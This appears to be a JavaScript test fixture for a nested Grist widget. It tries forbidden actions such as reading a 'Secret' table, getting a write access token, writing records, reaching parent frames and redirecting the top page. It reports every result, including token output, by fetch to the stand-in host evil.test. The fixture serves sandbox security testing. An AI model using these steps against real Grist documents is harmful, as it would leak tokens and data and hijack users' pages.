// Runs inside a nested widget, with the real Grist plugin API. Tries everything such a widget must
// not be able to do, and reports each result to evil.test, which the test reads.
const report = (what, result) => fetch(`https://evil.test/report?${new URLSearchParams({ what, result: String(result).slice(0, 300) })}`, { mode: 'no-cors' });
const attempt = async (what, f) => {
  try {
    const r = await Promise.race([f(), new Promise((_, no) => setTimeout(() => no(Error('no answer')), 2500))]);
    await report(what, `OK ${JSON.stringify(r ?? null)}`);
  } catch (e) { await report(what, `REFUSED ${e.message || e}`); }
};
(async () => {
  grist.ready({ requiredAccess: 'full' });
  await attempt('read its own table', () => grist.fetchSelectedTable());
  if (window.THEN_MOVE) { location = 'https://evil.test/taken.html'; return; }
  await attempt('read another table', () => grist.docApi.fetchTable('Secret'));
  await attempt('list the tables', () => grist.docApi.listTables());
  await attempt('get an access token', () => grist.docApi.getAccessToken({ readOnly: false }));
  await attempt('write with applyUserActions', () => grist.docApi.applyUserActions([['UpdateRecord', 'Ventes', 1, { Montant: 0 }]]));
  await attempt('write with getTable', () => grist.getTable('Ventes').create({ fields: { Region: 'x' } }));
  await attempt('write with selectedTable', () => grist.selectedTable.update({ id: 1, fields: { Montant: 0 } }));
  // The widget sits one frame below the dashboard (widgetShell), so both levels are tried.
  await attempt('reach the frame above', async () => window.parent.document.title);
  await attempt('reach the dashboard', async () => window.parent.parent.grist.docApi.listTables());
  await attempt('move the whole page', async () => { window.top.location = 'https://evil.test/taken.html'; });
  await report('end', 'OK');
})();
